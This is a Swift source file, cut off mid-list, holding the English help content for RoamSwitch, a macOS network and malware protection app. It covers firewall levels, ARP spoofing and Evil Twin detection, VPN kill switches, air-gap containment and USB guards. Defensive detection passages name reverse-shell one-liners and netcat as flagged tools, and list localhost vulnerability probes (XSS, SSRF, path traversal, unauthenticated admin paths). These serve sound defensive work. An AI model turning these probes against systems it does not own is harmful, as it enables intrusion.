// ─────────────────────────────────────────────────────────────────────────────
// Mirrored from the RoamSwitch app source tree — RoamSwitch 2.4.23 (build 263).
// The RoamSwitch app is the source of truth. Do NOT edit this copy: changes here
// are not compiled into the shipping app and are overwritten on the next sync.
// Regenerate with ./scripts/sync-from-roamswitch.sh — see SYNC.md.
// ─────────────────────────────────────────────────────────────────────────────
import Foundation

// English content for `RoamSwitchKnowledgeBase` (also the fallback language).
// Every entry id here must also exist in every other
// `RoamSwitchKnowledgeBaseContent_<lang>.swift` file.
extension RoamSwitchKnowledgeBase {
    static func labelsEn() -> MarkdownLabels {
        return MarkdownLabels(
            featuresTitle: "RoamSwitch Full Feature Specification & Architecture",
            featuresIntro: "How every RoamSwitch security feature works, its defaults, and its limitations.",
            alertsTitle: "RoamSwitch Alert & Notification Advice Catalog",
            alertsIntro: "Every notification banner, warning, and emergency window RoamSwitch shows, with its cause, the automatic defense taken, and recommended step-by-step actions.",
            settingsTitle: "RoamSwitch Settings & Operations Guide",
            settingsIntro: "Step-by-step guidance for every setting, toggle, allowlist, and policy in RoamSwitch.",
            troubleshootingTitle: "RoamSwitch Troubleshooting & FAQ",
            troubleshootingIntro: "Authoritative answers on common questions, permissions and approvals, Homebrew / ClamAV / blueutil setup, false positives, and the privacy design.",
            summary: "Summary",
            overview: "Overview",
            detailsHeading: "Details & Causes",
            adviceHeading: "What to Do",
            recommendation: "Recommendation",
            bestPractice: "Best Practice",
            advice: "Advice"
        )
    }

    static func contentEn() -> [LocalizedEntry] {
        var list: [LocalizedEntry] = []
        list.append(contentsOf: featuresEnNetwork())
        list.append(contentsOf: featuresEnMalware())
        list.append(contentsOf: featuresEnAudit())
        list.append(contentsOf: alertsEnNetwork())
        list.append(contentsOf: alertsEnMalware())
        list.append(contentsOf: settingsEn())
        list.append(contentsOf: troubleshootingEnSetup())
        list.append(contentsOf: troubleshootingEnOperation())
        return list
    }

    // MARK: - Features: network & devices

    private static func featuresEnNetwork() -> [LocalizedEntry] {
        return [
            LocalizedEntry(
                id: "feat_network_autoswitch",
                title: "Automatic Network Security Switching & PF Packet Filter (3 Levels)",
                summary: "Matches the current network's gateway MAC address against your registered networks and applies that network's protection level automatically. Unregistered networks get the Default Away Protection level (initially Maximum Lockdown). Available in the free edition.",
                details: """
                • 🟢 Trusted (Open - Unblocked): e.g. home. Firewall off; sharing services (SSH / SMB / Screen Sharing) and AirDrop allowed.
                • 🟡 Standard protection (Firewall & Stealth): e.g. work or tethering. The macOS firewall blocks every incoming connection, and stealth mode is turned on. It does not answer ping (ICMP echo requests) from outside, except over the Tailscale tunnel. Unlike Maximum Lockdown, file sharing, screen sharing and Remote Login (SSH) keep running, but no other machine can use them. Set a network to 🟢 Trusted when you want to accept connections or answer ping there.
                • 🔴 Maximum Lockdown (Sharing Blocked & AirDrop Off): cafés, public Wi-Fi, unregistered networks. All inbound blocked, incoming File Sharing and Screen Sharing connections refused (the services keep running), AirDrop disabled. It does not answer ping (ICMP echo requests) from outside, except over the Tailscale tunnel. Remote Login (SSH) is left running; the firewall refuses connections to it from other machines.
                • How it decides: on a network change it reads the gateway's MAC address and matches it against registered networks. Path events that don't change the gateway (DHCP renewal, Wi-Fi roaming) don't trigger a full re-evaluation.
                • Internals: the privileged helper `RoamSwitchHelper` (over XPC) manages a dedicated `pfctl` anchor, so packets are dropped at the kernel level.
                • Manual override: from Manual Override you can pick, per level, Until Disconnected (Recommended), For 1 Hour, For 4 Hours, or Until Manually Cleared (see set_manual_override).
                • Held at Standard protection by the state of this Mac (Pro, on by default): even on a network registered as Trusted (Open), the level is held at Standard protection while a sign of compromise on this Mac is on record. A sign is a record of high severity or more from ransomware (decoy files, entropy), the XProtect-linked runtime threat, credential honeytokens, browser credentials, reverse shells, the process-exec recorder or auto-launch entries (LaunchAgent/Daemon, shell start-up files and the like), made within the last 6 hours (the window is 1 to 72 hours with `defaults write com.tetsuharu.RoamSwitch RoamSwitch.DevicePosture.WindowHours -int N`). A record a person closed with “release” or “allow” does not count. ARP, network-settings, SSH brute-force, port-anomaly and ClickFix records do not count either, because they are not a compromise of this Mac. The level goes down to Standard protection only, never to Maximum Lockdown, and a manual override and an Air-Gap are left as they are. It is re-checked every minute and whenever a record is added, and you are told once when the level is lowered and once when it is restored. “I checked (restore trust)” in the menu ignores every sign made before that moment and restores the level at once. Turn it off with “Hold trusted networks at Standard protection when there are signs of compromise (Pro)” in the menu.
                • Switch notification: when the protection level changes (set by hand, Maximum Lockdown included), a notification gives the old and the new level and the reason (by hand, a registered network, an unregistered network, no network), and it is kept in the notification history. Applying the same level again, and the first level after launch, raise none. Lowering and restoring by the state of this Mac have their own notification, above.
                """,
                recommendation: "Register home and other safe offices via Register Current Network, and let Maximum Lockdown apply automatically everywhere else."
            ),
            LocalizedEntry(
                id: "feat_network_history_guard",
                title: "Network History Learning & Evil Twin (Look-alike Wi-Fi) Detection (Pro)",
                summary: "Learns, on this Mac only, which gateway MAC addresses each Wi-Fi SSID has used, and warns about a possible Evil Twin (fake access point) when you join an unknown SSID whose name is suspiciously close to a network you've used before.",
                details: """
                • What is learned: for each SSID, the gateway MAC addresses seen (up to 8 per SSID, for mesh Wi-Fi), stored in `~/Library/Application Support/RoamSwitch/network_history.json`. Up to 200 SSIDs, oldest evicted first. Nothing is sent off the device.
                • Look-alike test: case-insensitive edit (Levenshtein) distance. Names shorter than 6 characters are exempt, and the allowed distance grows slowly with length (1 to 2 characters), so generic default SSIDs like "ASUS" or "TP-Link_5G" colliding by chance never trigger it.
                • False-positive control: the same gateway hardware broadcasting a second SSID (guest network, renamed router) is not flagged. A known SSID seen with a new gateway MAC (router replaced) is recorded but never alerts on its own.
                • While ARP spoofing is detected, the observation is skipped so an attacker's MAC is never learned as legitimate.
                • The warning is a real-time alert, sent on Pro. The learned history is available via the MCP tool `get_network_history`.
                • macOS does not give the Wi-Fi name (SSID) to an app without the Location Services permission. Without the name, detection of look-alike fake access points does not run. The menu shows "connected (name unavailable)" and the encryption type is still checked without the name. Choose the menu item to read why, and to ask for the Location Services permission if you want (RoamSwitch does not read your Mac's location).
                """,
                recommendation: "If you get this warning, don't enter credentials on that Wi-Fi and confirm the real network name and location. A VPN tunnel (feat_vpn_tunnel) is the most reliable countermeasure."
            ),
            LocalizedEntry(
                id: "feat_arp_spoof_guard",
                title: "ARP Spoofing (Network Impersonation) Detection & Auto-Block (Pro)",
                summary: "Detects ARP spoofing, where an attacker on the same network impersonates the router to eavesdrop on or tamper with traffic (man-in-the-middle). On Maximum Lockdown networks it cuts the network immediately; on other levels it notifies you and lets you decide.",
                details: """
                • Detection: the default gateway's IP stays the same while its MAC address suddenly changes. Besides network-change events, a dedicated 15-second poll catches attacks that start mid-session.
                • Response: on a Maximum Lockdown network, immediate air-gap containment (feat_airgap_containment). On Trusted or Standard protection networks, notification only, and you can trigger containment from Ports & Devices Monitor with "ARP spoofing detected — cut all network now". This avoids false triggers from router reboots or mesh roaming, and stops a single forged ARP packet from being weaponized into a self-inflicted outage.
                • Default: the menu item "Auto-block on ARP spoofing (network impersonation) detection (Pro)" is turned on automatically the first time a Pro license is activated (set_pro_default_guards).
                • Role: this is the after-the-fact response. Prevention comes from Gateway ARP/NDP pinning (feat_gateway_arp_lock) and the VPN tunnel (feat_vpn_tunnel).
                • Incidents are recorded in the incident timeline (feat_containment_incident_timeline) as MITRE ATT&CK T1557.
                """,
                recommendation: "Keep it on. For stronger MITM protection add the VPN tunnel; for prevention without extra infrastructure add Gateway ARP/NDP pinning."
            ),
            LocalizedEntry(
                id: "feat_gateway_arp_lock",
                title: "Gateway ARP/NDP Pinning (Preventive) (Pro)",
                summary: "When you join an untrusted network, pins the MAC addresses of the gateway, the IPv6 router, and any on-link DNS server as static neighbor-cache entries, preventing ARP/NDP spoofing man-in-the-middle attacks before they start. Off by default.",
                details: """
                • Enable: Ports & Devices Monitor → "Pin gateway ARP/NDP on untrusted networks (preventive) (Pro)".
                • How: on connect it reads the current MAC addresses and the helper pins them as permanent entries with `arp -s` / `ndp -s`. The kernel then ignores forged ARP replies and neighbor advertisements for those IPs.
                • Scope: only those three kinds of entries. Nothing is pinned on Trusted (open) networks, so a home router reboot never breaks connectivity. Pins are cleared and re-created on every network change.
                • Limitation (trust on first use): the first MAC observed is trusted, so an attacker already present before you connected could get their MAC pinned. If you can't accept that assumption, use the VPN tunnel.
                • Reflected in the Mac Security Audit item "Gateway ARP Pinning (Preventive MITM Defense)".
                """,
                recommendation: "A good lightweight MITM defense when a VPN isn't practical. It can be combined with the VPN tunnel (the VPN is the primary defense, this is a supplement)."
            ),
            LocalizedEntry(
                id: "feat_vpn_tunnel",
                title: "VPN Tunnel (WireGuard / Tailscale, with Kill Switch) (Pro)",
                summary: "Automatically brings up an encrypted tunnel on untrusted networks so man-in-the-middle attacks see only ciphertext. Choose WireGuard (config file) or Tailscale (exit node) as the backend. It doesn't depend on L2 (ARP/NDP) integrity, making it the primary anti-MITM defense. No Network Extension entitlement required.",
                details: """
                • Backend: Ports & Devices Monitor → "VPN Tunnel (anti-MITM on untrusted networks) (Pro)" → Backend, then WireGuard or Tailscale. Only the selected backend runs.
                • WireGuard: requires Homebrew's `wireguard-tools` (`brew install wireguard-tools`). Import a config with "Import WireGuard config (.conf)…". You supply the config (Mullvad, IVPN, Proton VPN, your own server, your employer); RoamSwitch does not provide VPN servers.
                • WireGuard kill switch: pf `block drop all` with passes only for lo, the tunnel interface, the UDP handshake to the endpoint, DHCP, and ICMP. Nothing leaks in cleartext while the tunnel is down.
                • `DNS` in the config file: if it is set, that DNS is used while the VPN is connected and the secure DNS of DNS Threat Protection is not. When you disconnect, the DNS goes back automatically to match your DNS Threat Protection settings. With a config that has no `DNS`, secure DNS stays in use.
                • Tailscale: for people who already use Tailscale. RoamSwitch doesn't install it or log in; it reads `tailscale status` and runs `tailscale set --exit-node=<node>`. An exit node is required (all traffic goes through it). An offline exit node is shown in the status line. If it stops while in use, you are notified once and the VPN is not disconnected. If RoamSwitch left it off because it was offline, it reconnects automatically once the node is back online.
                • Only the Homebrew CLI of Tailscale works: `brew install tailscale` → `sudo tailscaled install-system-daemon` → `sudo tailscale up`. The Tailscale apps (the App Store version and the app from Tailscale's own site) can't be driven with `tailscale set` from outside the app, so pick the exit node in the Tailscale app and RoamSwitch handles status display and the kill switch only.
                • Tailscale kill switch (off by default, opt-in): pf passes only lo, Tailscale's utun, CGNAT 100.64.0.0/10, DNS, STUN 3478, 41641, TCP 443 to any destination (DERP uses it too), DHCP, and ICMP. Looser than WireGuard's ("hard to leak" rather than leak-proof), and on some networks it can interfere with Tailscale's own connectivity, hence optional. HTTPS and DNS traffic is not blocked and may go outside the VPN. If you run your own Headscale server, have it listen on port 443. On any other port, Tailscale can no longer connect if it is restarted while the kill switch is on. In that case, choose “Disconnect”, then connect again.
                • Automatic: tunnel / exit node up on untrusted networks, down on trusted ones. After you choose "Disconnect" for WireGuard, it stays off until you move to another network or choose "Connect now". If the license is no longer valid, the tunnel and kill switch are turned off, with one notification, when you move to another network or choose "Disconnect". Deactivating the license turns off the VPN that RoamSwitch connected and its kill switch right away.
                """,
                recommendation: "The most effective protection if you use public Wi-Fi often. Tailscale users: install the CLI and choose the Tailscale backend plus an exit node. Otherwise `brew install wireguard-tools` with your VPN provider's `.conf` is the easiest path."
            ),
            LocalizedEntry(
                id: "feat_airgap_containment",
                title: "Emergency Air-Gap Containment (Full Network Cut, Wi-Fi Radio Off, Auto-Restore Failsafe)",
                summary: "The shared emergency containment used when a serious threat is detected (ransomware, an XProtect malware finding, ARP spoofing, ClickFix). It blocks all inbound and outbound traffic. It also cuts connections that were already open. For low-confidence triggers (such as ClickFix), networking comes back automatically within 10 minutes at most, even after a crash or reboot. High-confidence triggers (a ransomware bait file, an XProtect finding, ARP spoofing on a Maximum Lockdown network, ARP containment started with “Cut all network now” from the spoof warning) never reopen by themselves: after up to 1 hour of full cutoff they drop to a degraded mode that keeps blocking new outbound connections.",
                details: """
                • How: the privileged helper loads pf `block drop all` (loopback excepted) and reads it back to confirm. Outbound is cut too, which stops exfiltration of keys or data to a C2 server. If applying fails it retries up to 3 times (8-second timeout each); if it still fails it says "Automatic Network Cutoff Failed" and asks you to disconnect manually. It never claims isolation that isn't real.
                • Wi-Fi radio off: pf only drops packets while the adapter stays associated, so ARP-spoofing, ransomware, and XProtect containment also turn the Wi-Fi radio itself off via `networksetup` (on by default; internal setting `RoamSwitch.AirGapAutoWiFiKillEnabled`). ClickFix containment does not turn the radio off.
                • Release: releasing from the emergency window or notification removes the pf block and turns Wi-Fi back on. The menu bar item “Release Air-Gap isolation” is always available, on the Free tier too and even if a Pro licence lapses mid-incident. Notices about the isolation state (started, degraded, released, failed) also reach Free users; detection alerts themselves stay Pro.
                • Failsafe: if nobody releases it (including after an app crash or a Mac reboot), a helper-side timer acts according to the trigger's confidence. Low confidence (ClickFix, generic heuristics, a plain manual Air-Gap with no warning): the air-gap is force-released after 10 minutes and the Wi-Fi radio restored. High confidence (ransomware bait file, XProtect finding, ARP spoofing on a Maximum Lockdown network, ARP containment started with “Cut all network now” from the spoof warning): full air-gap for up to 1 hour, then a degraded mode. In degraded mode new outbound connections (except DHCP) stay blocked but the Wi-Fi radio is back on so you can see which network you are on; it never opens on a timer. An isolation from a ransomware bait file or an XProtect finding stays until you release it. An ARP-spoofing isolation is released when you release it or a re-check verifies the cause is gone. The re-check starts about 10 minutes after the full cut and, when the cause is verified gone, lifts the isolation without waiting for the 1-hour cap (as the Linux edition does); while the Wi-Fi radio is off the ARP cache cannot be read, so this is checked once degraded mode brings the radio back. For ARP containment the re-check reads the ARP cache (only while the gateway's entry is missing it first sends one ARP request on the link, which the isolation does not drop because it is not IP traffic) and counts the cause as gone only when the trusted gateway MAC shows on 3 consecutive checks spanning at least 60 seconds (a different MAC, a missing or incomplete entry, a duplicate MAC or an unreadable cache starts over). Connections that were already open are cut when the air-gap engages and again when it degrades.
                • Boot gate: right after boot, until the app applies its policy, a default-deny pf boot gate is in effect; it releases itself after 90 seconds at most.
                """,
                recommendation: "When containment fires, read the notification first, quit suspicious apps and run a scan, then release. If you know it's a false positive, release it right away."
            ),
            LocalizedEntry(
                id: "feat_port_anomaly_guard",
                title: "Auto-Block Unknown Listening Ports & Dev Server Isolation (Pro)",
                summary: "Monitors every listening TCP port and, when an executable that wasn't exposed before suddenly starts listening on 0.0.0.0, blocks access to that port from the LAN. Dev servers and local AI servers can also be isolated to 127.0.0.1 with one click.",
                details: """
                • Monitoring: listening ports are scanned every 2 seconds (every 5 seconds when libproc returns nothing and the scan falls back to lsof). Identity is the executable path, so a known app merely switching port numbers doesn't trigger it. The state right after enabling is captured as the baseline.
                • Auto-block: when an unknown executable starts exposing a port, pf blocks external access only (the Mac itself and localhost can still use it). This catches a backdoor planted by a zero-day exploit without knowing the malware family.
                • Excluded: Apple-signed system daemons under `/System/Library` or `/usr/libexec` (e.g. rapportd, needed for Handoff, AirPlay, AirDrop). General-purpose tools under `/usr/bin` such as `/usr/bin/python3` or `/usr/bin/nc` are still flagged.
                • Dangerous services: identifies services often exposed without authentication, such as Redis (6379), MongoDB (27017), Memcached (11211), Elasticsearch (9200), VNC (5900), and local AI servers like Ollama (11434), LM Studio (1234), Gradio (7860), and vLLM (8000).
                • Dev server isolation: open the port from "Publicly Exposed Ports" and choose "🛡️ Port Security Audit…" → "Isolate Port" to restrict it to 127.0.0.1 (Pro).
                • False positives: allow permanently with the notification's "Allow" button or from the port audit screen. Turning the guard off (or a lapsed license) releases every block it created.
                • Automatic release: When an auto-blocked port is seen listening on 127.0.0.1 (this machine only) twice in a row, the block is lifted automatically and recorded in the notification history. If it is exposed to the network again, it is blocked again. A port you blocked by hand is never lifted.
                • Default: turned on automatically the first time Pro is activated. Incident history is available via the MCP tool `get_port_anomaly_incidents`.
                """,
                recommendation: "Bind dev servers and local LLMs to `127.0.0.1` (e.g. `OLLAMA_HOST=127.0.0.1 ollama serve`, `npm run dev -- -H 127.0.0.1`)."
            ),
            LocalizedEntry(
                id: "feat_active_vuln_scan",
                title: "Active Vulnerability Verification — Off by Default",
                summary: "For services detected on this Mac itself (127.0.0.1), checks with minimal read-only probes whether they actually answer without authentication. Off by default; requires explicit opt-in and a confirmation for every run.",
                details: """
                • Enable: Ports & Devices Monitor → "Active Vulnerability Verification". This only unlocks the "Run Active Verification" button in the port audit screen; it sends nothing on its own, and every run asks "Send the verification request?" first.
                • 127.0.0.1 only: nothing is ever sent to another host.
                • Unauthenticated access: single, short-timeout, non-destructive probes to Redis (PING), Memcached (stats), and MongoDB (listDatabases).
                • Generic dev servers: checks for CORS misconfiguration (reflected Origin with credentials), path traversal, open redirects, reflected XSS (a harmless marker with no script is sent by GET to see whether it is written into the page unescaped), and SSRF (a server that fetches a URL it is given, even one pointing at a listener of our own on this machine).
                • Known-CVE version match: for Redis / Memcached reachable without auth, reads the version with a non-destructive query and compares it with known CVE version ranges. No exploit payloads are sent.
                • For the development-server ports (127.0.0.1) it also checks for an admin page or API that answers without a login (probe webvuln-unauth-admin). With no cookie and no credentials it sends one GET to each of 7 fixed paths (/admin, /api/admin, /api/users, /api/v1/users, /api/v1/user, /actuator/env, /swagger-ui/index.html), and reports only when the answer is 200 and contains data (a non-empty JSON array, a JSON object that is not an error, an HTML page with a user table, or Swagger UI). A login page, a redirect, an SPA shell and {"error":"unauthorized"} are not reported. It never tries to log in, never guesses and never fuzzes. Its declared side effects are traces in the target's logs and a number of requests. It is meant to find apps that only hide a menu in the browser and never check authorization on the server.
                • Also available as the MCP tool `run_active_vuln_scan` (its probes go to localhost only).
                • In the MCP tool's result, a finding whose check was judged safe on an earlier run carries `previouslySafeAt` (the time of that run). It does not prove that a fix was undone: a different program on the same port looks the same.
                """,
                recommendation: "Enable it only when you want to confirm whether Redis, Docker, a local LLM, or similar running on your own Mac is really reachable without authentication."
            ),
            LocalizedEntry(
                id: "feat_nmap_nse",
                title: "nmap NSE Supplementary Scan (extra layer for Active Vulnerability Verification)",
                summary: "When Active Vulnerability Verification is also enabled, runs the system's installed nmap's \"safe\"-category NSE scripts against exposed ports to add protocol coverage this product's own probes don't have (SSH host keys, SMTP banners, etc.). The result is nmap's own judgment, not independently re-verified by this product.",
                details: """
                • Included automatically: runs automatically whenever "Active Vulnerability Verification (Active Reachability Check)" is enabled — there's no separate toggle for it. nmap is never installed automatically — this only takes effect if it's already installed on the system (e.g. via Homebrew); a no-op otherwise.
                • Script selection: `safe and not broadcast and not external`. Plain `safe` alone isn't enough — `broadcast` scripts query the whole LAN via multicast/broadcast, not just the target host, and `external` scripts (e.g. `vulners.nse`) actually send the detected service/version to a third party such as vulners.com. Both contradict this product's own design principle of touching only 127.0.0.1 and never any other host or external server, so they're excluded.
                • Timeout: 15 seconds per script (`--script-timeout 15s`). Some `safe` scripts can run indefinitely against non-standard HTTP APIs, starving results from other ports without this cap.
                • Scope: the same already-confirmed-open ports as Active Vulnerability Verification itself.
                """,
                recommendation: "Treat nmap's findings as reference information — review the content and act on it only if it's actually relevant."
            ),
            LocalizedEntry(
                id: "feat_usb_keyboard_guard",
                title: "Unauthorized USB / BadUSB Physical Port Guard (Keyboard Approval & Keystroke Timing Analysis) (Pro)",
                summary: "When an unknown USB keyboard or a modified cable (Rubber Ducky, O.MG Cable, Flipper Zero, and similar) is connected, that device's keystrokes are blocked until you approve it, preventing automated command injection. It also analyzes keystroke intervals and warns when they look scripted.",
                details: """
                • Detection: IOHIDManager spots new keyboards in real time. The built-in keyboard is trusted automatically.
                • Blocking: the unapproved device is seized exclusively (IOHIDDevice seize), so only that device's keystrokes stop reaching the system; other keyboards keep working. Only if seizing fails does it fall back to a CGEventTap block, which uses the Accessibility permission.
                • Approval: a front-most window offers "Trust & Allow" or "Reject & Keep Blocked". Allowed keyboards go on the allowlist.
                • Keystroke timing analysis: while blocked, the device's keystroke intervals are still measured. After at least 5 intervals, a mean of 12 ms or less, or a mean of 45 ms or less that is also very uniform (coefficient of variation 0.35 or less), raises a "shows signs of scripted input" warning. It captures machine-like speed and regularity no human produces, as supplementary evidence only; it doesn't change the block decision.
                • Off by default. Enable with Ports & Devices Monitor → "Unauthorized USB / BadUSB Physical Port Guard (Pro)"; manage the allowlist in "USB / BadUSB Guard Settings…". When you enable it, macOS asks for Input Monitoring permission. Without it, a newly connected keyboard cannot be detected.
                """,
                recommendation: "If you use external keyboards, register only the ones you connected yourself with Trust & Allow. Always reject and unplug a device that triggers the scripted-input warning."
            ),
            LocalizedEntry(
                id: "feat_usb_storage_guard",
                title: "Auto-Block Unauthorized USB Storage & ClamAV Auto-Scan (Pro)",
                summary: "A USB drive or external disk that isn't on the allowlist isn't mounted until you answer whether to allow or eject it (if the system extension isn't running, it is mounted read-only). Allowed devices are usable with their configured permission as soon as they are connected, and are scanned with ClamAV in the background.",
                details: """
                • Monitoring: DiskArbitration catches external / removable volume mounts instantly.
                • Unregistered devices: a dialog offers "Allow read-write", "Allow as Read-Only", or "Eject". The device is not mounted until you answer (if the system extension isn't running, it is remounted read-only). Eject unmounts and ejects immediately.
                • Allowed devices: the allowlist permission (Read-only / Read & Write) is applied as soon as the device is connected, and a ClamAV scan runs in the background while it stays usable. Only a device whose hardware identity differs from the one you allowed is kept read-only until the scan finishes.
                • Infection: if malware is found, the volume is ejected automatically and an urgent alert is sent.
                • Reformatted drives: if the volume UUID changes but the hardware identity including the serial number matches, the approval carries over (vendor/product ID alone never counts as a match).
                • Scope: covers data exfiltration and malicious payloads via storage. HID-type BadUSB devices pretending to be keyboards are handled by feat_usb_keyboard_guard.
                """,
                recommendation: "Allowlist only the USB drives you use for work, and prefer Read-only permission on Macs that handle sensitive data."
            ),
            LocalizedEntry(
                id: "feat_bluetooth_guard",
                title: "Auto-Off Bluetooth on Untrusted Networks (Pro)",
                summary: "When you join an away network where Maximum Lockdown applies, Bluetooth is turned off automatically to reduce exposure to unsolicited pairing and BLE attacks, and restored when you're back on a trusted network.",
                details: """
                • Tooling: macOS has no public API for toggling Bluetooth power, so RoamSwitch uses the open-source Homebrew tool `blueutil` (`brew install blueutil`). If it's missing, the menu shows setup guidance.
                • Restore: Bluetooth is turned back on at a trusted network only if it was on right before RoamSwitch turned it off; a choice you made yourself while away isn't overridden.
                • Off by default: many people use AirPods and similar at cafés, so silently cutting audio would be unwelcome. Opt-in.
                • If blueutil later goes missing, the guard does nothing. The menu shows "blueutil was not found, so it is stopped" and one notification is sent.
                """,
                recommendation: "If you don't use Bluetooth accessories while away, enable it to avoid radio scanning and unsolicited pairing."
            ),
            LocalizedEntry(
                id: "feat_beacon_periodicity_watch",
                title: "Periodic Connection Detection (Pro, Off by Default)",
                summary: "Notifies you when a program on this Mac keeps opening new connections to the same destination at nearly regular intervals. Update checks and sync clients do this, and so does malware that calls its server on a timer, so the notice only says that the connections are periodic and blocks nothing. Pro only, off by default.",
                details: """
                • How to open: menu item "Periodic connection detection (Pro)". It is off by default, even with Pro. It runs on RoamSwitch's network extension (the one Link Guard uses), so without the approved extension it does nothing (`get_guard_status` shows it as off, with `system_extension_not_approved` or `system_extension_not_active`).
                • What counts as periodic: new outbound TCP connections from one program to one destination, with at least 12 intervals, a mean interval between 20 seconds and 15 minutes, and a spread (coefficient of variation) of 0.2 or less. It says only that the connections are periodic and never names a cause, because update checks, sync clients and health checks are periodic too. It does not count UDP (QUIC), it does not see a program that keeps one connection open, and it does not flag irregular intervals.
                • The notice: names the program and the destination, the mean interval in seconds and the number of connections in a row, and gives the program's path, its signature (Team ID, or unsigned), the spread, the period in minutes and the program that started it. The same series is reported at most once a day. When many are found at once, 5 are announced one by one and the rest in one grouped notice. Notify only: nothing is blocked.
                • Not reported from the start: programs with a valid signature of one of 30 well-known developers (browsers, sync clients, mail and messaging apps, updaters, developer tools, for example Google, Microsoft, Mozilla, Dropbox, Slack, Zoom, Tailscale, Docker, GitHub and Anthropic), macOS's own programs in the system folders, and RoamSwitch's own programs. Apple's ssh, scp and sftp that connect to a private address on port 22 at intervals are kept only in the notification history. Connections to RoamSwitch's own event-forwarding destination are always reported and cannot be stopped, because a destination that does not work has to be seen.
                • Stopping notices: use the buttons on the notice, or type an entry in the menu item "Stopped periodic connection notices…". There are three kinds of entry: a signing Team ID (every program of that developer; the signature must be valid), a program path (that exact path) and a destination (a host name or IP address with an optional port, exact match). The notice has a button for the company, a button for the program, and "Stop this destination only".
                • Stopping by destination: "Stop this destination only" stops the destination paired with the program in the notice, so only that program's connections to that destination are stopped. When one program connects to many destinations, such as an app that runs virtual machines, you no longer have to stop the whole program. For a program the notice cannot name by Team ID or path (a shell, an interpreter or a network tool such as python or curl, or an unknown program), the button stops that destination for every program.
                • The list of stopped notices shows the developer's name as "Developer name (Team ID …)", or "Developer name unknown (Team ID …)" when none was found. The name is read from the signature when the entry is added, only to be shown, and is never used to match. An entry has no expiry and stays until you resume it; the list holds up to 64 entries, and the buttons on notices can be used 20 times a day. "Resume all stopped notices" in the window clears the list. A stopped notice is not sent and is not recorded in the notification history.
                • MCP: the `beaconPeriodicityWatch` entry of `get_guard_status` has `userExclusionCount` and `userExclusions` (kind, value, the paired program, developerName, addedAt, source), read only. Nothing can be stopped or resumed through MCP. `source` says how the entry was added (a button of the notice, or typed); entries saved by an earlier version have none.
                """,
                recommendation: "When a notice appears, check where the program came from and what the destination is. If you recognise it, stop its notices with the notice's buttons. If you do not, look at the program's path, its signature and the program that started it."
            ),
        ]
    }

    // MARK: - Features: malware & web protection

    private static func featuresEnMalware() -> [LocalizedEntry] {
        return [
            LocalizedEntry(
                id: "feat_webmail_download_guard",
                title: "Web & Mail Protection (Auto-Scan & Quarantine Downloads) (Pro)",
                summary: "Watches files saved from browsers, Mail, Slack, Discord, and similar with FSEvents, scans them with a static signature check and ClamAV, and moves threats to the quarantine vault.",
                details: """
                • Watched folders: by default `~/Downloads`, `~/Desktop`, `~/Documents`, and Mail's download folder. Add or remove folders with "⚙️ Manage Watched Folders…".
                • Download source: identified from the `com.apple.quarantine` extended attribute macOS attaches.
                • Two-layer check: an on-device static signature check (textbook reverse-shell one-liners and similar; works even without ClamAV) plus a ClamAV scan. A static-signature hit is quarantined regardless of ClamAV's verdict, and if ClamAV disagrees the notification says it may be a false positive.
                • Quarantine: threats are moved to `~/Library/Application Support/RoamSwitch/Quarantine/` (never deleted). If the move fails, the notification says quarantine failed and asks you to delete the file manually.
                • EICAR test file: the harmless industry-standard test signature is neither quarantined nor blocked and raises no notification; it is only recorded in the notification history (feat_notification_history).
                • First folder access: before macOS's permission prompt, a one-time notice explains that it is a legitimate permission for this scanning feature.
                • Pickle-format AI model warnings: see feat_ai_model_guard.
                """,
                recommendation: "Install ClamAV and enable it, and add any custom browser download folder to the watched folders."
            ),
            LocalizedEntry(
                id: "feat_web_rules",
                title: "Web Shell & Malicious Web Code Detection (PHP / JS / JSP / ASP / .htaccess) (Pro)",
                summary: "Detects malicious code at the web-application layer (web shells, obfuscated injectors, PHP disguised as images, .htaccess abuse) with a small rule language that uses no regular expressions. Developer web folders are also scanned daily and on demand.",
                details: """
                • Where rules come from: three layers: the rules built into the product, a signed daily feed (receive-only; saved to `~/Library/Application Support/RoamSwitch/web_rules.json`), and your own rules (`~/Library/Application Support/RoamSwitch/rules.d/*.json`). Your own rule files are read only if they belong to you or root and are not writable by group or others.
                • Checking what you wrote: the JSON Schema of a rule file can be written out from Settings with "Export the schema" (`~/Library/Application Support/RoamSwitch/web_rules.schema.json`). Point your editor at it for key completion and typo warnings. "Check a rule file…" shows, for the file you pick, how many rules are usable, the typos (an unknown key comes with the closest known key as a suggestion) and which existing rules it would replace. When a custom rule replaces a built-in or feed rule with the same id, Settings shows it as a note, not a warning.
                • Instant detection: applied in the same static inspection to web files saved or changed in the folders watched by Web & Mail Protection (feat_webmail_download_guard). Unlike the Linux edition it cannot block before access; everything is detected after the fact (EndpointSecurity is not used).
                • Developer web folders: `~/Sites`, `/Library/WebServer/Documents`, `~/Herd`, `~/Library/Application Support/Herd`, `/Applications/MAMP/htdocs`, `~/Library/Application Support/Local`, `~/Local Sites`, the folders of the package CVE check, and the folders watched by Web & Mail Protection are scanned once a day and on demand. The daily scan does not enter `node_modules` (dependencies) or `.git` (the instant detection in watched folders and a manual scan of a chosen folder do check `node_modules`). Test folders such as `tests` and `fixtures` are not subject to the rules.
                • PHP session folders: the same scan reads the files named `sess_...` in the PHP session folders (`session.save_path` in the php.ini of Homebrew, MAMP and Herd; when it is not set, `/tmp`, `/private/var/tmp` and the temporary folder; MAMP's `tmp/php`). A folder is listed, never walked, and files that do not start with `sess_` are not opened. A session file that mixes PHP code into the upload_progress value is critical; one with a PHP opening tag in a session value is high. Critical goes to the quarantine vault; high is notified only.
                • Domain check: "Check domains" in Settings checks SPF, DMARC, MTA-STS and the registration expiry of the domains you enter (up to 20), and shows CAA and DNSSEC for information. By default it looks up nothing; it runs only when you enter domains and press the button. This Mac's `dig` asks the resolver for TXT, CAA, DS and MX records, and `curl` asks the RDAP server of the TLD's registry (after reading IANA's public list, which holds no domain name) and, for a domain with MX and `_mta-sts` TXT records, the domain's own mta-sts host. The result is only shown on screen; nothing is stored or scheduled.
                • Quarantine: by default only critical detections go through the same flow as other threats (moved to the quarantine vault; restore or delete from "Manage Quarantined Files"). High detections only produce a notification, the hook and a list in Settings; the file is not touched (you can also choose "Quarantine critical and high" or "Do not quarantine (notify only)"). Medium and low are report-only and stay in the notification history. A file you "Exclude & Restore" is not detected again by Web Rules (a separate list from ClamAV's exclusions).
                • Post-detection hook: put an executable at `~/Library/Application Support/RoamSwitch/hooks/post-detection` and it runs on every detection, with JSON on standard input (it must belong to you or root, not be writable by group or others, and so must its parent folder; stopped after 30 seconds).
